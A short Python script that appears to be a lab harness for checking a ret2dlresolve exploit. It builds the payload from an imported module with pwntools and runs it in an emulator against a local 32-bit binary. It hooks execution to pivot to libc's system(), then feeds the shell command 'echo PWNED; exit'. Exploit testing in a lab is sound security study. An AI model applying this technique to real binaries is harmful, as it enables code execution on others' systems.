import sys
from pathlib import Path

LAB = Path(r"C:\lab2a")
sys.path.insert(0, str(LAB / "src")); sys.path.insert(0, str(LAB / "src" / "advanced"))

from pwn import ELF, context
context.log_level = "error"

import ret2dlresolve_manual as m
from verify.emu import Emu

elf = ELF(str(m.BIN), checksec=False)
payload = m.build_payload(elf)
print("payload len", len(payload), "index", m.build_payload.__doc__)

emu = Emu("ret2dlresolve", echo=False)
emu.make_writable(0x804A000, 0x2000)


def setup(ql):
    base = emu.libc_base()
    emu.pivot_system(base + 0x3ada0)


emu.ql.hook_address(setup, 0x804853c)
emu.feed(payload + b"\n", b"echo PWNED; exit\n")
emu.run()
print("errors:", emu.errors)
print("eip:", hex(emu.ql.arch.regs.eip), "esp:", hex(emu.ql.arch.regs.esp))
print("last maps near eip:", [hex(m[0]) + "-" + hex(m[1]) for m in emu.ql.mem.map_info
                              if m[0] <= emu.ql.arch.regs.eip < m[1]])
print(emu.text[:300])
